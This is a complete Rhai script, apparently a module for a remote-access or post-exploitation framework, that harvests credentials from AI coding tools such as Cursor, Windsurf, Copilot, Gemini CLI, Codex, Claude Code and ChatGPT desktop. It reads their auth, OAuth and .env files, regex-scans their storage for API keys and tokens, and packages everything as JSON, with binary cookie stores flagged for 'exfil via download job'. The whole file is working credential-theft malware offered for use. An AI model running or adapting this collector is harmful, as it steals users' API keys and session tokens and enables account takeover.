// cred_aitools.rhai - AI tool session and credential collector.
//
// BLUF: pulls session stores and credential files for AI IDEs and AI CLI
// tools on this host and returns them as one JSON document. These files
// hold provider API keys, OAuth tokens and chat state; they are usually
// readable without decryption.
//
// Coverage:
// - Cursor, Cursor Insiders, Windsurf, Windsurf Next:
// User/globalStorage state.vscdb + storage.json, Codeium auth sessions
// - GitHub Copilot: ~/.copilot/{config,hosts}.json, VS Code globalStorage
// - Gemini CLI: ~/.gemini config, .env and credential files
// - Kiro: ~/.aws/sso/cache/kiro-*.json
// - Codex: ~/.codex/{auth.json,config.toml}
// - Claude Code: ~/.claude.json, ~/.claude/{credentials,settings}.json
// - ChatGPT desktop (Windows): Cookies store + token scan
// - JetBrains AI assistant quota files (found by name search)
//
// Text files are capped at 64 KiB, binary stores (state.vscdb, Cookies)
// are reported with path and size only - parse them offline. A bounded
// secret-pattern scan runs over each tool's storage directory. Missing
// paths are reported as absent, never as errors.
//
// Note: the secret scan loop lives at script top level on purpose - the
// Rhai engine allows deeper expressions there than inside fn bodies.
//
// Usage:
// cred_aitools -> resolve the home directory from the environment
// cred_aitools <home> -> explicit home directory (tests, mounted images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let secret_re = "(sk-[A-Za-z0-9_-]{20,}|ghp_[A-Za-z0-9]{36}|github_pat_[A-Za-z0-9_]{22,}|ya29\\.[0-9A-Za-z_-]{20,}|AIza[0-9A-Za-z_-]{35}|xox[baprs]-[0-9A-Za-z-]{10,})";
let max_text_bytes = 65536;      // 64 KiB per text file
let max_scan_bytes = 262144;     // 256 KiB per scanned file
let max_scan_files = 200;        // per storage directory
let max_scan_hits = 64;          // per storage directory
let max_depth = 3;

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

// Text file entry with a size cap; binary or unreadable files are
// reported readable:false with size only.
fn text_entry(path, cap) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    let content = internal_read(path);
    if content.starts_with("Error:") {
        return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size + ",\"readable\":false}";
    }
    let trunc = content.len() > cap;
    if trunc { content = content.sub_string(0, cap); }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"truncated\":" + trunc + ",\"content\":\"" + esc(content) + "\"}";
}

// Binary store entry: metadata only (offline parse target).
fn bin_entry(path) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"readable\":false,\"note\":\"binary store; exfil via download job and parse offline\"}";
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_aitools: could not determine a home directory"; }

let roaming = if is_windows { env_or("APPDATA", home + sep + "AppData" + sep + "Roaming") }
    else if is_mac { home + sep + "Library" + sep + "Application Support" }
    else { env_or("XDG_CONFIG_HOME", home + sep + ".config") };

print_log("cred_aitools: scanning AI tool stores (" + platform + ")");

// ── Discovery: which tools exist, which dirs need a secret scan ────────
// Linux config dirs are capitalized the same way ("Cursor", "Windsurf").
let ides = [
    ["Cursor", "cursor"],
    ["Cursor - Insiders", "cursor_insiders"],
    ["Windsurf", "windsurf"],
    ["Windsurf - Next", "windsurf_next"],
];
let ide_gs = [];
let ide_exists = [];
for ide in ides {
    let gs = roaming + sep + ide[0] + sep + "User" + sep + "globalStorage";
    ide_gs.push(gs);
    ide_exists.push(internal_exists(gs) == "true");
}

let copilot_home = home + sep + ".copilot";
let copilot_gs = roaming + sep + "Code" + sep + "User" + sep + "globalStorage" + sep + "github.copilot";
let copilot_scan_dir = roaming + sep + "Code" + sep + "User" + sep + "globalStorage";
let copilot_present = internal_exists(copilot_home) == "true" || internal_exists(copilot_gs) == "true";

let gemini_dir = home + sep + ".gemini";
let gemini_present = internal_exists(gemini_dir) == "true";

let chatgpt_dir = roaming + sep + "ChatGPT";
let chatgpt_present = internal_exists(chatgpt_dir) == "true";

// Scan jobs in fixed order: present IDEs, copilot, gemini, chatgpt.
let scan_dirs = [];
for i in 0..ides.len() {
    if ide_exists[i] { scan_dirs.push(ide_gs[i]); }
}
if copilot_present { scan_dirs.push(copilot_scan_dir); }
if gemini_present { scan_dirs.push(gemini_dir); }
if chatgpt_present { scan_dirs.push(chatgpt_dir); }

// ── Secret scan pass (top level; see header note) ──────────────────────
let scan_hits = [];    // JSON fragment per job: {"file":..,"match":..} joined
let scan_n = [];
for dir in scan_dirs {
    let hits = "";
    let n = 0;
    let scanned = 0;
    let stack = [[dir, 0]];
    while stack.len() > 0 {
        if scanned >= max_scan_files || n >= max_scan_hits { break; }
        let item = stack.pop();
        let d = item[0];
        let depth = item[1];
        let depth_next = depth + 1;
        for e in ls_entries(d) {
            let ename = e[0];
            let eisdir = e[1];
            let esize = e[2];
            let full = d + sep + ename;
            if eisdir {
                if depth < max_depth { stack.push([full, depth_next]); }
                continue;
            }
            if esize <= 0 || esize > max_scan_bytes { continue; }
            scanned += 1;
            let content = internal_read(full);
            if content.starts_with("Error:") { continue; }
            let found = internal_regex_findall(secret_re, content);
            if found.starts_with("Error") { continue; }
            let i = 0;
            loop {
                let m = internal_json_get(found, i + "");
                if m == "null" || n >= max_scan_hits { break; }
                if hits != "" { hits += ","; }
                hits += "{\"file\":\"" + esc(full) + "\",\"match\":\"" + esc(m) + "\"}";
                n += 1;
                i += 1;
            }
        }
    }
    scan_hits.push(hits);
    scan_n.push(n);
}

// ── Build the tools array ──────────────────────────────────────────────
let tools = "[";
let tools_present = 0;
let secrets_total = 0;
let jcur = 0;

// AI IDEs: Cursor / Windsurf family.
for i in 0..ides.len() {
    let tag = ides[i][1];
    let gs = ide_gs[i];
    if tools != "[" { tools += ","; }
    if !ide_exists[i] {
        tools += "{\"tool\":\"" + tag + "\",\"present\":false}";
        continue;
    }
    let base = roaming + sep + ides[i][0] + sep + "User";
    let hits = scan_hits[jcur];
    let hn = scan_n[jcur];
    jcur += 1;
    secrets_total += hn;
    tools_present += 1;
    tools += "{\"tool\":\"" + tag + "\",\"present\":true,\"root\":\"" + esc(gs) +
             "\",\"state_vscdb\":" + bin_entry(gs + sep + "state.vscdb") +
             ",\"storage_json\":" + text_entry(gs + sep + "storage.json", max_text_bytes) +
             ",\"codeium_sessions\":" + text_entry(base + sep + "codeium.windsurf-windsurf_auth.sessions", max_text_bytes) +
             ",\"secret_hits\":" + hn + ",\"secrets\":[" + hits + "]}";
}

// GitHub Copilot.
let copilot = "{\"tool\":\"github_copilot\",\"present\":false}";
if copilot_present {
    let hits = scan_hits[jcur];
    let hn = scan_n[jcur];
    jcur += 1;
    secrets_total += hn;
    tools_present += 1;
    copilot = "{\"tool\":\"github_copilot\",\"present\":true" +
              ",\"config_json\":" + text_entry(copilot_home + sep + "config.json", max_text_bytes) +
              ",\"hosts_json\":" + text_entry(copilot_home + sep + "hosts.json", max_text_bytes) +
              ",\"vscode_store\":" + bin_entry(copilot_gs) +
              ",\"secret_hits\":" + hn + ",\"secrets\":[" + hits + "]}";
}
if tools != "[" { tools += ","; }
tools += copilot;

// Gemini CLI.
let gemini = "{\"tool\":\"gemini\",\"present\":false}";
if gemini_present {
    let hits = scan_hits[jcur];
    let hn = scan_n[jcur];
    jcur += 1;
    secrets_total += hn;
    tools_present += 1;
    gemini = "{\"tool\":\"gemini\",\"present\":true,\"root\":\"" + esc(gemini_dir) + "\"" +
             ",\"config_json\":" + text_entry(gemini_dir + sep + "config.json", max_text_bytes) +
             ",\"dot_env\":" + text_entry(gemini_dir + sep + ".env", max_text_bytes) +
             ",\"oauth_creds\":" + text_entry(gemini_dir + sep + "oauth_creds.json", max_text_bytes) +
             ",\"google_accounts\":" + text_entry(gemini_dir + sep + "google_accounts.json", max_text_bytes) +
             ",\"secret_hits\":" + hn + ",\"secrets\":[" + hits + "]}";
}
if tools != "[" { tools += ","; }
tools += gemini;

// Kiro (AWS SSO cache entries).
let sso = home + sep + ".aws" + sep + "sso" + sep + "cache";
let kiro = "{\"tool\":\"kiro\",\"present\":false}";
if internal_exists(sso + sep + "kiro-auth-token.json") == "true" ||
   internal_exists(sso + sep + "kiro-profile.json") == "true" {
    tools_present += 1;
    kiro = "{\"tool\":\"kiro\",\"present\":true" +
           ",\"auth_token\":" + text_entry(sso + sep + "kiro-auth-token.json", max_text_bytes) +
           ",\"profile\":" + text_entry(sso + sep + "kiro-profile.json", max_text_bytes) + "}";
}
if tools != "[" { tools += ","; }
tools += kiro;

// Codex.
let codex_dir = home + sep + ".codex";
let codex = "{\"tool\":\"codex\",\"present\":false}";
if internal_exists(codex_dir) == "true" {
    tools_present += 1;
    codex = "{\"tool\":\"codex\",\"present\":true,\"root\":\"" + esc(codex_dir) + "\"" +
            ",\"auth_json\":" + text_entry(codex_dir + sep + "auth.json", max_text_bytes) +
            ",\"config_toml\":" + text_entry(codex_dir + sep + "config.toml", max_text_bytes) + "}";
}
if tools != "[" { tools += ","; }
tools += codex;

// Claude Code.
let claude_dir = home + sep + ".claude";
let claude = "{\"tool\":\"claude_code\",\"present\":false}";
if internal_exists(claude_dir) == "true" || internal_exists(home + sep + ".claude.json") == "true" {
    tools_present += 1;
    claude = "{\"tool\":\"claude_code\",\"present\":true" +
             ",\"claude_json\":" + text_entry(home + sep + ".claude.json", max_text_bytes) +
             ",\"credentials_json\":" + text_entry(claude_dir + sep + "credentials.json", max_text_bytes) +
             ",\"settings_json\":" + text_entry(claude_dir + sep + "settings.json", max_text_bytes) + "}";
}
if tools != "[" { tools += ","; }
tools += claude;

// ChatGPT desktop (Windows install).
let chatgpt = "{\"tool\":\"chatgpt_desktop\",\"present\":false}";
if chatgpt_present {
    let hits = scan_hits[jcur];
    let hn = scan_n[jcur];
    jcur += 1;
    secrets_total += hn;
    tools_present += 1;
    chatgpt = "{\"tool\":\"chatgpt_desktop\",\"present\":true,\"root\":\"" + esc(chatgpt_dir) + "\"" +
              ",\"cookies_store\":" + bin_entry(chatgpt_dir + sep + "Cookies") +
              ",\"secret_hits\":" + hn + ",\"secrets\":[" + hits + "]}";
}
if tools != "[" { tools += ","; }
tools += chatgpt;

// JetBrains AI assistant quota files.
let jb = "{\"tool\":\"jetbrains_ai\",\"present\":false}";
let jb_root = roaming + sep + "JetBrains";
if internal_exists(jb_root) == "true" {
    let found = internal_find_files(jb_root, "AIAssistantQuotaManager2.xml", 6);
    if !found.starts_with("Error") {
        let files = "";
        let n = 0;
        let i = 0;
        loop {
            let p = internal_json_get(found, i + "");
            if p == "null" || n >= 4 { break; }
            if files != "" { files += ","; }
            files += text_entry(p, max_text_bytes);
            n += 1;
            i += 1;
        }
        if n > 0 {
            tools_present += 1;
            jb = "{\"tool\":\"jetbrains_ai\",\"present\":true,\"quota_files\":[" + files + "]}";
        }
    }
}
if tools != "[" { tools += ","; }
tools += jb;
tools += "]";

print_log("cred_aitools: " + tools_present + " tool(s) present, " + secrets_total + " secret hit(s)");
return "{\"source\":\"ai_tools\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"tools_present\":" + tools_present +
       ",\"secret_hits_total\":" + secrets_total +
       ",\"tools\":" + tools + "}";
